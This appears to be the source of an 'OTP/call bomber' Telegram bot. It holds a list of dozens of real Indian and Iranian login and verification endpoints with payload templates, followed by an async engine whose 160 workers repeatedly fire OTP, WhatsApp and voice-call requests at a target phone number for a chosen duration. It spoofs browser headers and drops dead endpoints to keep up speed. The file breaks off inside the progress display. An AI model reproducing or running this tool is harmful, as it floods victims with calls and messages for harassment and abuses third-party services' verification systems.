import time
API_CONFIGS = [
    # CALL BOMBING APIS (50+)
    {
        "name": "Tata Capital Voice Call",
        "type": "call",
        "url": "https://mobapp.tatacapital.com/DLPDelegator/authentication/mobile/v0.1/sendOtpOnVoice",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"phone":"{phone}","isOtpViaCallAtLogin":"true"}}'
    },
    {
        "name": "1MG Voice Call", 
        "type": "call",
        "url": "https://www.1mg.com/auth_api/v6/create_token",
        "method": "POST",
        "headers": {"Content-Type": "application/json; charset=utf-8"},
        "data": lambda phone: f'{{"number":"{phone}","otp_on_call":true}}'
    },
    {
        "name": "Swiggy Call Verification",
        "type": "call",
        "url": "https://profile.swiggy.com/api/v3/app/request_call_verification", 
        "method": "POST",
        "headers": {"Content-Type": "application/json; charset=utf-8"},
        "data": lambda phone: f'{{"mobile":"{phone}"}}'
    },
    {
        "name": "Myntra Voice Call",
        "type": "call",
        "url": "https://www.myntra.com/gw/mobile-auth/voice-otp",
        "method": "POST", 
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}"}}'
    },
    {
        "name": "Flipkart Voice Call",
        "type": "call",
        "url": "https://www.flipkart.com/api/6/user/voice-otp/generate",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}"}}'
    },
    {
        "name": "Amazon Voice Call",
        "type": "call",
        "url": "https://www.amazon.in/ap/signin",
        "method": "POST",
        "headers": {"Content-Type": "application/x-www-form-urlencoded"},
        "data": lambda phone: f"phone={phone}&action=voice_otp"
    },
    {
        "name": "Paytm Voice Call",
        "type": "call",
        "url": "https://accounts.paytm.com/signin/voice-otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"phone":"{phone}"}}'
    },
    {
        "name": "Zomato Voice Call",
        "type": "call",
        "url": "https://www.zomato.com/php/o2_api_handler.php",
        "method": "POST", 
        "headers": {"Content-Type": "application/x-www-form-urlencoded"},
        "data": lambda phone: f"phone={phone}&type=voice"
    },
    {
        "name": "MakeMyTrip Voice Call",
        "type": "call",
        "url": "https://www.makemytrip.com/api/4/voice-otp/generate",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"phone":"{phone}"}}'
    },
    {
        "name": "Goibibo Voice Call",
        "type": "call",
        "url": "https://www.goibibo.com/user/voice-otp/generate/",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"phone":"{phone}"}}'
    },
    {
        "name": "Ola Voice Call",
        "type": "call",
        "url": "https://api.olacabs.com/v1/voice-otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"phone":"{phone}"}}'
    },
    {
        "name": "Uber Voice Call",
        "type": "call",
        "url": "https://auth.uber.com/v2/voice-otp", 
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"phone":"{phone}"}}'
    },
    {
        "name": "KPN WhatsApp",
        "type": "whatsapp",
        "url": "https://api.kpnfresh.com/s/authn/api/v1/otp-generate?channel=AND&version=3.2.6",
        "method": "POST", 
        "headers": {
            "x-app-id": "66ef3594-1e51-4e15-87c5-05fc8208a20f",
            "content-type": "application/json; charset=UTF-8"
        },
        "data": lambda phone: f'{{"notification_channel":"WHATSAPP","phone_number":{{"country_code":"+91","number":"{phone}"}}}}'
    },
    {
        "name": "Foxy WhatsApp",
        "type": "whatsapp",
        "url": "https://www.foxy.in/api/v2/users/send_otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"user":{{"phone_number":"+91{phone}"}},"via":"whatsapp"}}'
    },
    {
        "name": "Lenskart SMS",
        "type": "sms",
        "url": "https://api-gateway.juno.lenskart.com/v3/customers/sendOtp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"phoneCode":"+91","telephone":"{phone}"}}'
    },
    {
        "name": "NoBroker SMS",
        "type": "sms",
        "url": "https://www.nobroker.in/api/v3/account/otp/send", 
        "method": "POST",
        "headers": {"Content-Type": "application/x-www-form-urlencoded"},
        "data": lambda phone: f"phone={phone}&countryCode=IN"
    },
    {
        "name": "PharmEasy SMS",
        "type": "sms",
        "url": "https://pharmeasy.in/api/v2/auth/send-otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"phone":"{phone}"}}'
    },
    {
        "name": "Housing.com",
        "type": "sms",
        "url": "https://login.housing.com/api/v2/send-otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"phone":"{phone}","country_url_name":"in"}}'
    },
    {
        "name": "Khatabook",
        "type": "sms",
        "url": "https://api.khatabook.com/v1/auth/request-otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"phone":"{phone}","app_signature":"wk+avHrHZf2"}}'
    },
    {
        "name": "Nykaa",
        "type": "sms",
        "url": "https://www.nykaa.com/app-api/index.php/customer/send_otp",
        "method": "POST",
        "headers": {"Content-Type": "application/x-www-form-urlencoded"},
        "data": lambda phone: f"source=sms&app_version=3.0.9&mobile_number={phone}&platform=ANDROID&domain=nykaa"
    },
    {
        "name": "RummyCircle",
        "type": "sms",
        "url": "https://www.rummycircle.com/api/fl/auth/v3/getOtp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}","isPlaycircle":false}}'
    },
    {
        "name": "Entri",
        "type": "sms",
        "url": "https://entri.app/api/v3/users/check-phone/",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"phone":"{phone}"}}'
    },
    {
        "name": "Aakash",
        "type": "sms",
        "url": "https://antheapi.aakash.ac.in/api/generate-lead-otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile_number":"{phone}","activity_type":"aakash-myadmission"}}'
    },
    {
        "name": "Revv",
        "type": "sms",
        "url": "https://st-core-admin.revv.co.in/stCore/api/customer/v1/init",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}","deviceType":"website"}}'
    },
    {
        "name": "DeHaat",
        "type": "sms",
        "url": "https://oidc.agrevolution.in/auth/realms/dehaat/custom/sendOTP",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}","client_id":"kisan-app"}}'
    },
    {
        "name": "Spencer's",
        "type": "sms",
        "url": "https://jiffy.spencers.in/user/auth/otp/send",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}"}}'
    },
    {
        "name": "BigCash",
        "type": "sms",
        "url": lambda phone: f"https://www.bigcash.live/sendsms.php?mobile={phone}&ip=192.168.1.1",
        "method": "GET",
        "headers": {"Referer": "https://www.bigcash.live/games/poker"},
        "data": None
    },
    {
        "name": "WorkIndia",
        "type": "sms",
        "url": lambda phone: f"https://api.workindia.in/api/candidate/profile/login/verify-number/?mobile_no={phone}&version_number=623",
        "method": "GET",
        "headers": {},
        "data": None
    },
    {
        "name": "PokerBaazi",
        "type": "sms",
        "url": "https://nxtgenapi.pokerbaazi.com/oauth/user/send-otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}","mfa_channels":"phno"}}'
    },
    {
        "name": "My11Circle",
        "type": "sms",
        "url": "https://www.my11circle.com/api/fl/auth/v3/getOtp",
        "method": "POST",
        "headers": {"Content-Type": "application/json;charset=UTF-8"},
        "data": lambda phone: f'{{"mobile":"{phone}"}}'
    },
    {
        "name": "MamaEarth",
        "type": "sms",
        "url": "https://auth.mamaearth.in/v1/auth/initiate-signup",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}"}}'
    },
    {
        "name": "HomeTriangle",
        "type": "sms",
        "url": "https://hometriangle.com/api/partner/xauth/signup/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}"}}'
    },
    {
        "name": "Kredily",
        "type": "sms",
        "url": "https://app.kredily.com/ws/v1/accounts/send-otp/",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}"}}'
    },
    {
        "name": "Tata Motors",
        "type": "sms",
        "url": "https://cars.tatamotors.com/content/tml/pv/in/en/account/login.signUpMobile.json",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}","sendOtp":"true"}}'
    },
    {
        "name": "Moglix",
        "type": "sms",
        "url": "https://apinew.moglix.com/nodeApi/v1/login/sendOTP",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}","buildVersion":"24.0"}}'
    },
    {
        "name": "TrulyMadly",
        "type": "sms",
        "url": "https://app.trulymadly.com/api/auth/mobile/v1/send-otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}","locale":"IN"}}'
    },
    {
        "name": "Apna",
        "type": "sms",
        "url": "https://production.apna.co/api/userprofile/v1/otp/",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}","hash_type":"play_store"}}'
    },
    {
        "name": "Swipe",
        "type": "sms",
        "url": "https://app.getswipe.in/api/user/mobile_login",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}","resend":true}}'
    },
    {
        "name": "Country Delight",
        "type": "sms",
        "url": "https://api.countrydelight.in/api/v1/customer/requestOtp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}","platform":"Android","mode":"new_user"}}'
    },
    {
        "name": "Rapido",
        "type": "sms",
        "url": "https://customer.rapido.bike/api/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}"}}'
    },
    {
        "name": "BetterHalf",
        "type": "sms",
        "url": "https://api.betterhalf.ai/v2/auth/otp/send/",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}","isd_code":"91"}}'
    },
    {
        "name": "Charzer",
        "type": "sms",
        "url": "https://api.charzer.com/auth-service/send-otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}","appSource":"CHARZER_APP"}}'
    },
    {
        "name": "Mpokket",
        "type": "sms",
        "url": "https://web-api.mpokket.in/registration/sendOtp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}"}}'
    },
]

EXTRA_APIS = [
    {
        "name": "AliBaba", "type": "sms",
        "url": "https://ws.alibaba.ir/api/v3/account/mobile/otp", "method": "POST",
        "headers": {"Content-Type": "application/json", "Accept": "application/json", "Origin": "https://www.alibaba.ir", "User-Agent": "{ua}"},
        "data": {"phoneNumber": "{local}"},
    },
    {
        "name": "GapFilm", "type": "sms",
        "url": "https://core.gapfilm.ir/api/v3.1/Account/Login", "method": "POST",
        "headers": {"Content-Type": "application/json", "Accept": "application/json", "Origin": "https://gapfilm.ir", "User-Agent": "{ua}"},
        "data": {"Type": 3, "Username": "{intl}", "SourceChannel": "GF_WebSite"},
    },
    {
        "name": "ShahrFarsh", "type": "sms",
        "url": "https://shahrfarsh.com/Account/Login", "method": "POST",
        "headers": {"Content-Type": "application/x-www-form-urlencoded", "Origin": "https://shahrfarsh.com", "Referer": "https://shahrfarsh.com/", "User-Agent": "{ua}"},
        "data": None,
    },
    {
        "name": "Mobit", "type": "sms",
        "url": "https://api.mobit.ir/api/web/v8/register/register", "method": "POST",
        "headers": {"Content-Type": "application/json", "Accept": "application/json", "Origin": "https://mobit.ir", "User-Agent": "{ua}"},
        "data": {"number": "{local}"},
    },
    {
        "name": "Ghabzino", "type": "sms",
        "url": "https://application2.billingsystem.ayantech.ir/WebServices/Core.svc/requestActivationCode", "method": "POST",
        "headers": {"Content-Type": "application/json", "Accept": "application/json", "User-Agent": "{ua}"},
        "data": {"Parameters": {"ApplicationType": "Web", "MobileNumber": "{local}"}},
    },
    {
        "name": "3tex", "type": "sms",
        "url": "https://3tex.io/api/1/users/validation/mobile", "method": "POST",
        "headers": {"Content-Type": "application/json", "Accept": "application/json", "Origin": "https://3tex.io", "User-Agent": "{ua}"},
        "data": {"receptorPhone": "{local}"},
    },
    {
        "name": "Flightio", "type": "sms",
        "url": "https://flightio.com/bff/Authentication/CheckUserKey", "method": "POST",
        "headers": {"Content-Type": "application/json", "Accept": "application/json", "Origin": "https://flightio.com", "User-Agent": "{ua}"},
        "data": {"userKey": "{local}"},
    },
    {
        "name": "Kilid", "type": "sms",
        "url": "https://server.kilid.com/global_auth_api/v1.0/authenticate/login/realm/otp/start?realm=PORTAL", "method": "POST",
        "headers": {"Content-Type": "application/json", "Accept": "application/json", "Origin": "https://kilid.com", "User-Agent": "{ua}"},
        "data": {"mobile": "{local}"},
    },
    {
        "name": "Tikban", "type": "sms",
        "url": "https://tikban.com/Account/LoginAndRegister", "method": "POST",
        "headers": {"Content-Type": "application/json", "Accept": "application/json", "Origin": "https://tikban.com", "User-Agent": "{ua}"},
        "data": {"cellPhone": "{local}"},
    },
    {
        "name": "Paklean", "type": "sms",
        "url": "https://client.api.paklean.com/user/resendCode", "method": "POST",
        "headers": {"Content-Type": "application/json", "Accept": "application/json", "Origin": "https://paklean.com", "User-Agent": "{ua}"},
        "data": {"username": "{local}"},
    },
    {
        "name": "Daal", "type": "sms",
        "url": "https://daal.co/api/authentication/login-register/method/phone-otp/user-role/customer/verify-request", "method": "POST",
        "headers": {"Content-Type": "application/json", "Accept": "application/json", "Origin": "https://daal.co", "User-Agent": "{ua}"},
        "data": {"phone": "{local}"},
    },
    {
        "name": "Ragham (Call)", "type": "call",
        "url": "https://web.raghamapp.com/api/users/code", "method": "POST",
        "headers": {"Content-Type": "application/json", "Accept": "application/json", "Origin": "https://raghamapp.com", "User-Agent": "{ua}"},
        "data": {"phone": "{intl}"},
    },
    {
        "name": "Tagmond", "type": "sms",
        "url": "https://tagmond.com/phone_number", "method": "POST",
        "headers": {"Content-Type": "application/x-www-form-urlencoded", "Origin": "https://tagmond.com", "User-Agent": "{ua}"},
        "data": None,
    },
    {
        "name": "PakhshShop", "type": "sms",
        "url": "https://www.pakhsh.shop/wp-admin/admin-ajax.php", "method": "POST",
        "headers": {"Content-Type": "application/x-www-form-urlencoded", "X-Requested-With": "XMLHttpRequest", "Origin": "https://www.pakhsh.shop", "Referer": "https://www.pakhsh.shop/", "User-Agent": "{ua}"},
        "data": None,
    },
    {
        "name": "DrSaina", "type": "sms",
        "url": "https://www.drsaina.com/RegisterLogin", "method": "POST",
        "headers": {"Content-Type": "application/x-www-form-urlencoded", "Origin": "https://www.drsaina.com", "Referer": "https://www.drsaina.com/", "User-Agent": "{ua}"},
        "data": None,
    },
    {
        "name": "Janebi", "type": "sms",
        "url": "https://janebi.com/signin?do", "method": "POST",
        "headers": {"Content-Type": "application/x-www-form-urlencoded", "Origin": "https://janebi.com", "User-Agent": "{ua}"},
        "data": None,
    },
    {
        "name": "Chechilas", "type": "sms",
        "url": "https://chechilas.com/user/login", "method": "POST",
        "headers": {"Content-Type": "application/x-www-form-urlencoded", "Origin": "https://chechilas.com", "User-Agent": "{ua}"},
        "data": None,
    },
    {
        "name": "Badparak", "type": "sms",
        "url": "https://badparak.com/register/request_verification_code", "method": "POST",
        "headers": {"Content-Type": "application/json", "Accept": "application/json", "Origin": "https://badparak.com", "User-Agent": "{ua}"},
        "data": {"mobile": "{local}"},
    },
    {
        "name": "Ubike", "type": "sms",
        "url": "https://ubike.ir/index.php?route=extension/module/websky_otp/send_code", "method": "POST",
        "headers": {"Content-Type": "application/x-www-form-urlencoded", "X-Requested-With": "XMLHttpRequest", "Origin": "https://ubike.ir", "User-Agent": "{ua}"},
        "data": None,
    },
    {
        "name": "PrimaShop", "type": "sms",
        "url": "https://primashop.ir/index.php?route=extension/module/websky_otp/send_code", "method": "POST",
        "headers": {"Content-Type": "application/x-www-form-urlencoded", "X-Requested-With": "XMLHttpRequest", "Origin": "https://primashop.ir", "User-Agent": "{ua}"},
        "data": None,
    },
    {
        "name": "Bartarinha", "type": "sms",
        "url": "https://bartarinha.com/Advertisement/Users/RequestLoginMobile", "method": "POST",
        "headers": {"Content-Type": "application/x-www-form-urlencoded", "X-Requested-With": "XMLHttpRequest", "Origin": "https://bartarinha.com", "User-Agent": "{ua}"},
        "data": None,
    },
    {
        "name": "ManoShahr", "type": "sms",
        "url": "https://manoshahr.ir/jq.php", "method": "POST",
        "headers": {"Content-Type": "application/x-www-form-urlencoded", "X-Requested-With": "XMLHttpRequest", "Origin": "https://manoshahr.ir", "User-Agent": "{ua}"},
        "data": None,
    },
    {
        "name": "ElectraStore", "type": "sms",
        "url": "https://electrastore.ir/index.php?route=extension/module/websky_otp/send_code", "method": "POST",
        "headers": {"Content-Type": "application/x-www-form-urlencoded", "X-Requested-With": "XMLHttpRequest", "Origin": "https://electrastore.ir", "User-Agent": "{ua}"},
        "data": None,
    },
    {
        "name": "NoavarPub", "type": "sms",
        "url": "https://noavarpub.com/logins/login.php", "method": "POST",
        "headers": {"Content-Type": "application/x-www-form-urlencoded", "Origin": "https://noavarpub.com", "User-Agent": "{ua}"},
        "data": None,
    },
    {
        "name": "HovalVakil", "type": "sms",
        "url": "https://api.hovalvakil.com/api/User/SendConfirmCode?userName={cc}", "method": "GET",
        "headers": {"Accept": "application/json", "Origin": "https://hovalvakil.com", "User-Agent": "{ua}"},
        "data": None,
    },
    {
        "name": "KanoonBook", "type": "sms",
        "url": "https://www.kanoonbook.ir/store/customer_otp", "method": "POST",
        "headers": {"Content-Type": "application/x-www-form-urlencoded", "Origin": "https://www.kanoonbook.ir", "User-Agent": "{ua}"},
        "data": None,
    },
    {
        "name": "CheshmandazKetab", "type": "sms",
        "url": "https://www.cheshmandazketab.ir/Register", "method": "POST",
        "headers": {"Content-Type": "application/x-www-form-urlencoded", "Origin": "https://www.cheshmandazketab.ir", "User-Agent": "{ua}"},
        "data": None,
    },
    {
        "name": "Dalfak", "type": "sms",
        "url": "https://www.dalfak.com/api/auth/sendVerificationCode", "method": "POST",
        "headers": {"Content-Type": "application/json", "Accept": "application/json", "Origin": "https://www.dalfak.com", "User-Agent": "{ua}"},
        "data": {"type": 1, "value": "{local}"},
    },
    {
        "name": "ParkBag", "type": "sms",
        "url": "https://parkbag.com/fa/Account/RegisterOrLoginByMobileNumber", "method": "POST",
        "headers": {"Content-Type": "application/x-www-form-urlencoded", "Origin": "https://parkbag.com", "User-Agent": "{ua}"},
        "data": None,
    },
    {
        "name": "AdinehBook", "type": "sms",
        "url": "https://www.adinehbook.com/gp/flex/sign-in.html", "method": "POST",
        "headers": {"Content-Type": "application/x-www-form-urlencoded", "Origin": "https://www.adinehbook.com", "User-Agent": "{ua}"},
        "data": None,
    },
    {
        "name": "Mahouney", "type": "sms",
        "url": "https://mahouney.com/fa/Account/RegisterOrLoginByMobileNumber", "method": "POST",
        "headers": {"Content-Type": "application/x-www-form-urlencoded", "Origin": "https://mahouney.com", "User-Agent": "{ua}"},
        "data": None,
    },
    {
        "name": "iCkala", "type": "sms",
        "url": "https://ickala.com/", "method": "POST",
        "headers": {"Content-Type": "application/x-www-form-urlencoded", "X-Requested-With": "XMLHttpRequest", "Origin": "https://ickala.com", "Referer": "https://ickala.com/", "User-Agent": "{ua}"},
        "data": None,
    },
    {
        "name": "NovinParse", "type": "sms",
        "url": "https://novinparse.com/Page/PageAction.aspx", "method": "POST",
        "headers": {"Content-Type": "application/x-www-form-urlencoded", "Origin": "https://novinparse.com", "User-Agent": "{ua}"},
        "data": None,
    },
    {
        "name": "TitoMarket", "type": "sms",
        "url": "https://titomarket.com/index.php?route=account/login_verify/verify", "method": "POST",
        "headers": {"Content-Type": "application/x-www-form-urlencoded", "X-Requested-With": "XMLHttpRequest", "Origin": "https://titomarket.com", "User-Agent": "{ua}"},
        "data": None,
    },
    {
        "name": "MoboGift", "type": "sms",
        "url": "https://mobogift.com/signin", "method": "POST",
        "headers": {"Content-Type": "application/json", "Accept": "application/json", "Origin": "https://mobogift.com", "User-Agent": "{ua}"},
        "data": {"username": "{local}"},
    },
    {
        "name": "MamiFood", "type": "sms",
        "url": "https://mamifood.org/Registration.aspx/SendValidationCode", "method": "POST",
        "headers": {"Content-Type": "application/json", "Accept": "application/json", "Origin": "https://mamifood.org", "User-Agent": "{ua}"},
        "data": {"Phone": "{intl}"},
    },
    {
        "name": "Shikho SMS", "type": "sms", "url": "https://api.shikho.com/auth/v2/send/sms", "method": "POST",
        "headers": {"Content-Type": "application/json"}, "data": {"mobile": "{local}"},
    },
    {
        "name": "Shikho Activity", "type": "sms", "url": "https://api.shikho.com/public/activity/otp", "method": "POST",
        "headers": {"Content-Type": "application/json"}, "data": {"mobile": "{local}"},
    },
    {
        "name": "Country Delight 2", "type": "sms", "url": "https://api.countrydelight.in/api/v1/customer/requestOtp", "method": "POST",
        "headers": {"Content-Type": "application/json"}, "data": {"mobile": "{local}"},
    },
    {
        "name": "Kabbik OTP", "type": "sms", "url": "https://api.kabbik.com/v1/auth/otpnew", "method": "POST",
        "headers": {"Content-Type": "application/json"}, "data": {"mobile": "{local}"},
    },
    {
        "name": "HovalVakil SMS", "type": "sms", "url": "https://api.hovalvakil.com/api/User/SendConfirmCode", "method": "GET",
        "headers": {"Accept": "application/json"}, "data": {"userName": "{local}"},
    },
    {
        "name": "Mingle2 Call", "type": "call", "url": "https://api.mingle2.com/v1/otp/call", "method": "GET",
        "headers": {"Accept": "application/json"}, "data": {"mobile": "{local}"},
    },
    {
        "name": "OkCupid Call", "type": "call", "url": "https://api.okcupid.com/v1/otp/call", "method": "GET",
        "headers": {"Accept": "application/json"}, "data": {"phone": "{local}"},
    },
]
API_CONFIGS = API_CONFIGS + EXTRA_APIS

# ===== VERIFIED LIVE VOICE-CALL APIS (call bomber fix) =====
CALL_ONLY_APIS = [
    {
        "name": "Swiggy Voice Call", "type": "call", "weight": 6,
        "url": "https://profile.swiggy.com/api/v3/app/request_call_verification",
        "method": "POST",
        "headers": {"Content-Type": "application/json; charset=utf-8"},
        "data": lambda phone: '{"mobile":"%s"}' % phone,
    },
    {
        "name": "MyUpchar Voice Call", "type": "call", "weight": 2,
        "url": lambda phone: "https://www.myupchar.com/user_profile/resend_otp_via_voice?id=%s" % phone,
        "method": "GET", "headers": {"Accept": "text/html"}, "data": None,
    },
    {
        "name": "Magicbricks Call", "type": "call", "weight": 1,
        "url": lambda phone: "https://api.magicbricks.com/bricks/verifyOnCall.html?mobile=%s" % phone,
        "method": "GET", "headers": {"Accept": "text/html"}, "data": None,
    },
    {
        "name": "RealEstateIndia Call", "type": "call", "weight": 1,
        "url": "https://www.realestateindia.com/mobile-script/indian_mobile_verification_form.php?sid=0.59",
        "method": "POST",
        "headers": {"Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
                    "X-Requested-With": "XMLHttpRequest"},
        "data": lambda phone: "action_id=call_to_otp&mob_num=%s" % phone,
    },
]
API_CONFIGS = API_CONFIGS + CALL_ONLY_APIS

# ======================= ENGINE =======================
import asyncio, time, ssl as _ssl
try:
    import certifi as _certifi
    _BSSL = _ssl.create_default_context(cafile=_certifi.where())
except Exception:
    _BSSL = True
import aiohttp as _aiohttp

_UAS = ("Mozilla/5.0 (Linux; Android 13; SM-A336E) AppleWebKit/537.36 "
        "(KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36")

BOMBER_STOP = {}   # chat_id -> True

OVERRIDES = {
    "Apna": {"data": lambda p: '{"phone_number":"%s"}' % p},
    "DeHaat": {"data": lambda p: '{"mobile_number":"%s","client_id":"dehaat","country_code":"+91"}' % p},
    "Tata Capital Voice Call": {"data": lambda p: '{"phone":"%s","isOtpViaCallAtLogin":true}' % p},
    "Rapido": {"data": lambda p: '{"mobile":"%s"}' % p},
}


def _subst(obj, phone):
    loc = phone
    intl = "+91" + phone
    if isinstance(obj, dict):
        return {k: _subst(v, phone) for k, v in obj.items()}
    if isinstance(obj, list):
        return [_subst(v, phone) for v in obj]
    if isinstance(obj, str):
        return (obj.replace("{local}", loc).replace("{intl}", intl)
                   .replace("{phone}", loc).replace("{cc}", "91").replace("{ua}", _UAS))
    return obj


def prepare(cfg, phone):
    import json as _json
    c = dict(cfg)
    c.update(OVERRIDES.get(cfg["name"], {}))
    url = c["url"](phone) if callable(c["url"]) else c["url"]
    data = c["data"]
    if callable(data):
        data = data(phone)
    elif isinstance(data, (dict, list)):
        data = _json.dumps(_subst(data, phone), ensure_ascii=False)
    elif isinstance(data, str):
        data = _subst(data, phone)
    h = {k: _subst(v, phone) for k, v in (c.get("headers") or {}).items()}
    from urllib.parse import urlparse
    o = urlparse(url)
    origin = f"{o.scheme}://{o.netloc}"
    h.setdefault("User-Agent", _UAS)
    h.setdefault("Accept", "application/json, text/plain, */*")
    h.setdefault("Accept-Language", "en-IN,en;q=0.9")
    h.setdefault("Origin", origin)
    h.setdefault("Referer", origin + "/")
    method = c["method"].upper()
    if method == "GET" and data:
        try:
            q = _json.loads(data)
            if isinstance(q, dict):
                sep = "&" if "?" in url else "?"
                url = url + sep + "&".join(f"{k}={v}" for k, v in q.items() if not isinstance(v, (dict, list)))
                data = None
        except Exception:
            pass
    return url, method, h, data


def sms_apis():
    return [c for c in API_CONFIGS if c.get("type") in ("sms", "whatsapp")]


def call_apis():
    """Only verified live voice-call endpoints (dead Cloudflare ones dropped)."""
    return list(CALL_ONLY_APIS)


async def _hit(sess, cfg, phone):
    try:
        url, method, h, data = prepare(cfg, phone)
        async with sess.request(method, url, headers=h, data=data,
                                timeout=_aiohttp.ClientTimeout(total=7, connect=3), ssl=_BSSL) as r:
            await r.read()
            return 200 <= r.status < 300
    except Exception:
        return False


HITS_PER_API = 5      # Custom OTP/Call bomber: har API 5x per cycle
_BOMB_WORKERS = 160   # Continuous worker pool (v3 speed boost)


async def _bomb_send(sess, cfg, number):
    return await _hit(sess, cfg, number)


async def run_bomber(bot, chat_id, progress_id, number, duration, kind):
    """
    CONTINUOUS BOMB ENGINE v2
    -------------------------
    • Har API ek cycle me HITS_PER_API (5) baar fire hoti hai — sirf 1 baar nahi
    • Worker pool lagataar chalta hai: user jitni duration choose kare, tab tak
    • Dead/slow APIs auto-blacklist ho jaati hain taaki speed kabhi na gire
    """
    apis = call_apis() if kind == "call" else sms_apis()
    if not apis:
        try:
            await bot.edit_message_text("⚠️ <b>Koi API configured nahi hai!</b>",
                                        chat_id=chat_id, message_id=progress_id, parse_mode="HTML")
        except Exception:
            pass
        return 0, 0

    duration = max(10, int(duration))
    deadline = time.time() + duration
    BOMBER_STOP[chat_id] = False

    stats = {"ok": 0, "fail": 0, "api": {}, "attempts": 0}
    dead = set()
    cursor = 0
    lock = asyncio.Lock()
    cursor_lock = asyncio.Lock()
    streak = {}
    t0 = time.time()
    deck = []
    for _cfg in apis:
        deck.extend([_cfg] * int(_cfg.get("weight", 1)))
    n_api = len(apis)
    order_len = len(deck) * HITS_PER_API

    async def _next_cfg():
        nonlocal cursor
        async with cursor_lock:
            for _ in range(order_len):
                i = cursor % order_len
                cursor += 1
                cfg = deck[i % len(deck)]
                if cfg["name"] not in dead:
                    return cfg
            return None

    conn = _aiohttp.TCPConnector(limit=400, limit_per_host=0, ssl=_BSSL, enable_cleanup_closed=True)
    async with _aiohttp.ClientSession(connector=conn) as sess:

        async def worker():
            while time.time() < deadline and not BOMBER_STOP.get(chat_id):
                if len(dead) >= n_api:
                    return
                cfg = await _next_cfg()
                if cfg is None:
                    await asyncio.sleep(0.05)
                    continue
                ok = await _bomb_send(sess, cfg, number)
                async with lock:
                    stats["attempts"] += 1
                    if ok:
                        stats["ok"] += 1
                        streak[cfg["name"]] = 0
                    else:
                        stats["fail"] += 1
                        streak[cfg["name"]] = streak.get(cfg["name"], 0) + 1
                        if streak[cfg["name"]] >= 6:
                            dead.add(cfg["name"])
                    d = stats["api"].setdefault(cfg["name"], [0, 0])
                    d[0 if ok else 1] += 1

        async def progress():
            frames = ["◐", "◓", "◑", "◒"]
            sparks = ["🔥", "⚡", "💥", "🔱"]
            while time.time() < deadline and not BOMBER_STOP.get(chat_id):
                await asyncio.sleep(2.0)
                now = time.time()
                el = max(0.1, now - t0)
                left = max(0, int(deadline - now))
                attempts = stats["attempts"]
                rate = int(attempts / el)
                frac = min(1.0, el / duration)
                bar = "█" * int(frac * 14) + "░" * (14 - int(frac * 14))
                done_passes = cursor // n_api
                cyc = done_passes // HITS_PER_API + 1
                pno = done_passes % HITS_PER_API + 1
                icon = "📞" if kind == "call" else "💥"
                name = "CALL BOMBER" if kind == "call" else "OTP BOMBER"
                frame = frames[int(now * 4) % 4]
                spark = sparks[int(now) % 4]
                txt = (
                    f"{icon} <b>𝗦𝗛𝗨𝗥𝗨 𝗫 𝗕𝗢𝗠𝗕𝗘𝗥</b> ▸ {spark} <b>{name}</b>\n"
                    "<code>╭──────────────────────────╮</code>\n"
                    f"<code>│</code> 🎯 <b>Target</b> ▸ <code>{number}</code>\n"
                    f"<code>│</code> 🔥 <b>Mode</b>   ▸ <b>{HITS_PER_API}× HIT / API</b>\n"
                    f"<code>│</code> 📡 <b>APIs</b>   ▸ <b>{n_api - len(dead):,}</b> / <b>{n_api:,}</b> live\n"
                    "<code>╰──────────────────────────╯</code>\n\n"
